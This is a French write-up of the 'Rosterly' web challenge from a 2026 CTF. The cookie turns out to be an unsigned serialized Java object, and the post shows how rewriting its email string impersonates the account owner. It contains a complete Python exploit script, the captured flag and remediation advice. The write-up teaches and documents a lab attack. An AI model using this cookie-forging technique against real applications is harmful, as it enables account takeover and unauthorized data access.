---
title: "Hack The Holidays CTF 2026 : Rosterly (Web, Désérialisation Java)"
description: "Un cookie contenant un objet Java non signé, où il suffit de changer l'email."
date: 2026-12-28 21:40:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, deserialization, authentication-bypass, java]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Désérialisation non sécurisée (contournement d'authentification) |
| **Difficulté** | Hard (250 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{3eebf04663b4e956adb4f76ccea657b5}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### Falsification d'un token de session Java sérialisé et non signé

**Présentation.** Rosterly est un outil de planning et de pointage pour équipes en rotation, avec un export paie. Le mot important est « export » : un export réservé aux managers et propriétaires, donc un contrôle d'accès à malmener.

**Reconnaissance.** On s'inscrit via `POST /signup` (nom, email, mot de passe). Une fois connecté, le serveur pose un cookie « remember me » :

```
Set-Cookie: rsto_keep=rO0ABXNyAB9jb20ucm9zdGVybHkuYXV0aC5SZW1lbWJlclRva2Vu...
```

Le préfixe `rO0AB` est un signal énorme. En base64, `rO0AB` décode en octets `AC ED 00 05` : les magic bytes de la sérialisation Java (`ObjectOutputStream`). Le cookie n'est pas un identifiant opaque, c'est un objet Java sérialisé transporté en clair.

![Le cookie rsto_keep décodé](/assets/img/posts/hack-the-holidays-2026/rosterly/fig1_cookie.png){: .shadow .rounded-10 }

**La vulnérabilité : objet Java sérialisé et non signé.** En décodant le cookie, on lit le nom de la classe et ses champs :

```
com.rosterly.auth.RememberToken
  issuedAt : long      (date d'emission)
  email    : String    (ex: "ufd3nzkb@example.com")  <-- en clair dans les octets
```

Deux faits capitaux : l'email de l'utilisateur apparaît en clair dans les octets du cookie, et il n'y a aucune signature / HMAC protégeant l'intégrité de l'objet. Le serveur désérialise ce cookie et fait confiance au champ `email` pour savoir qui on est. Donc si je remplace l'email dans les octets, le serveur m'identifiera comme n'importe quel autre utilisateur. C'est une falsification de session / confiance en des données contrôlées par le client, appuyée sur une désérialisation non sécurisée (CWE-502 / CWE-565).

**Identifier la cible : le propriétaire du compte.** Reste à savoir quel email usurper. En explorant le portail, `/portal/exports` contient la « run key » signée avec la mention explicite « visible to the account owner only », et `/portal/people` est l'annuaire, où la cible est Dana Whitlock (Founder and Owner). Les emails de l'annuaire sont obfusqués par Cloudflare (`data-cfemail`), mais en décodant ceux qui sont visibles on déduit le format `<initiale>.<nom>@northline.example`, donc Dana Whitlock devient `d.whitlock@northline.example`.

![Décodage des emails et cible owner](/assets/img/posts/hack-the-holidays-2026/rosterly/fig2_target.png){: .shadow .rounded-10 }

**Forger le token.** La sérialisation Java encode une `String` ainsi : l'octet `0x74` (`TC_STRING`), une longueur sur 2 octets (big-endian), puis les octets UTF-8. Pour forger le token on prend les octets du cookie légitime, on coupe la dernière `String` (l'email d'origine, en fin de buffer), on réécrit `0x74` + `len(nouvel_email)` sur 2 octets + `nouvel_email`, et on ré-encode en base64. Aucune compilation Java n'est nécessaire, on manipule directement les octets. On renvoie le cookie forgé comme `rsto_keep` et on demande `/portal/exports`.

**Capture du flag.**

![Accès owner et run key](/assets/img/posts/hack-the-holidays-2026/rosterly/fig3_flag.png){: .shadow .rounded-10 }

Avec le cookie forgé (`email = d.whitlock@northline.example`), `/portal/exports` répond 200 et affiche la run key réservée au propriétaire : le flag.

**Flag :** `WEBVERSE{3eebf04663b4e956adb4f76ccea657b5}`

### Exploit final (script A vers Z)

`exploit.py` : inscription (récupération d'un `rsto_keep` légitime), réécriture de la String email vers l'owner, requête `/portal/exports`, extraction du flag.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Rosterly" (Hack The Holiday's 2026, HARD, 250 pts)
---------------------------------------------------------------------------
Le cookie "remember me" `rsto_keep` est un objet Java SERIALISE et NON SIGNE
(com.rosterly.auth.RememberToken{ issuedAt:long, email:String }). Le serveur
desserialise ce cookie et fait confiance au champ `email` pour identifier
l'utilisateur. Il suffit de reecrire l'email dans les octets pour usurper le
proprietaire du compte (Dana Whitlock) et lire la "run key" reservee a l'owner.

Usage : python exploit.py https://<instance>.mystery-challenges...
"""
import sys, re, base64, random, string, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
TARGET_EMAIL = "d.whitlock@northline.example"   # proprietaire (owner)

def signup():
    """Cree un compte lambda et renvoie le cookie rsto_keep (objet Java serialise)."""
    s = requests.Session()
    u = "u" + "".join(random.choices(string.ascii_lowercase + string.digits, k=7))
    s.post(BASE + "/signup",
           data={"name": "Test", "email": u + "@example.com", "password": "Passw0rd!123"},
           allow_redirects=True, timeout=20)
    return s.cookies.get("rsto_keep")

def forge(orig_b64, new_email):
    """Remplace la String email dans l'objet Java serialise (TC_STRING = 0x74,
    suivi d'une longueur sur 2 octets big-endian, puis des octets UTF-8)."""
    b = base64.b64decode(orig_b64)
    # l'email d'origine est la derniere String de l'objet : on retrouve son prefixe
    m = list(re.finditer(b"\x74(..)", b))           # 0x74 = TC_STRING
    # on prend la derniere occurrence dont la longueur annoncee colle a la fin du buffer
    for mm in reversed(m):
        ln = int.from_bytes(mm.group(1), "big")
        if mm.end() + ln == len(b):
            prefix = b[:mm.start()]
            e = new_email.encode()
            return base64.b64encode(prefix + b"\x74" + len(e).to_bytes(2, "big") + e).decode()
    raise RuntimeError("structure du token non reconnue")

def main():
    orig = signup()
    print("[*] rsto_keep original :", orig[:48], "...")
    tok = forge(orig, TARGET_EMAIL)
    print("[*] rsto_keep forge (email =", TARGET_EMAIL, ") :", tok[:48], "...")

    s = requests.Session()
    s.cookies.set("rsto_keep", tok)
    r = s.get(BASE + "/portal/exports", timeout=20)
    print("[*] /portal/exports :", r.status_code, "len", len(r.text))
    m = re.search(r"WEBVERSE\{[^}]+\}", r.text)
    print("\n[+] FLAG :", m.group(0) if m else "(voir la section run key de /portal/exports)")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** On crée un compte lambda, ce qui nous donne un cookie « remember me » `rsto_keep` qui se révèle être un objet Java sérialisé en clair et non signé, contenant notre email. On identifie le propriétaire du compte (Dana Whitlock) et on déduit son adresse via le format d'email de l'annuaire. On réécrit alors, octet par octet, la chaîne `email` du cookie pour y mettre celle de l'owner, on renvoie ce cookie forgé, et le serveur, qui désérialise et fait confiance au champ, nous authentifie comme propriétaire. La page `/portal/exports`, réservée à l'owner, nous livre la run key : le flag.

**La logique derrière le challenge.** Le coeur du problème est la confiance accordée à une donnée côté client sans contrôle d'intégrité. Le développeur a choisi de matérialiser le « remember me » par un objet métier sérialisé (pratique), mais a oublié deux garde-fous essentiels : le chiffrement/signature (le cookie est lisible et modifiable par l'utilisateur) et la vérification (le serveur ne recoupe pas le token avec un secret serveur). L'identité de l'utilisateur n'est donc plus décidée par le serveur mais dictée par le cookie. S'ajoute un second danger propre à Java : désérialiser un flux contrôlé par l'attaquant (`ObjectInputStream`) est intrinsèquement dangereux et peut, selon les librairies présentes, mener bien plus loin que l'usurpation, jusqu'à l'exécution de code via des gadget chains. Ici, la simple falsification du champ suffit.

**Comment corriger les failles.** Il ne faut jamais faire confiance à un identifiant d'utilisateur transporté côté client sans protection cryptographique. Un cookie « remember me » doit être soit un identifiant opaque aléatoire pointant vers une entrée serveur (table de tokens), soit un jeton signé (HMAC) et idéalement chiffré, dont le serveur vérifie la signature avant toute utilisation. Il faut proscrire la désérialisation Java d'entrées utilisateur : préférer un format de données sans exécution (JSON) et, si la sérialisation native est imposée, mettre en place des filtres de désérialisation (`ObjectInputFilter`, liste blanche de classes). Enfin, le contrôle d'accès à `/portal/exports` ne doit pas reposer sur le seul email du token mais sur un rôle vérifié côté serveur rattaché à une session de confiance.

---

*Challenge résolu par **0xR3v3ng3r***
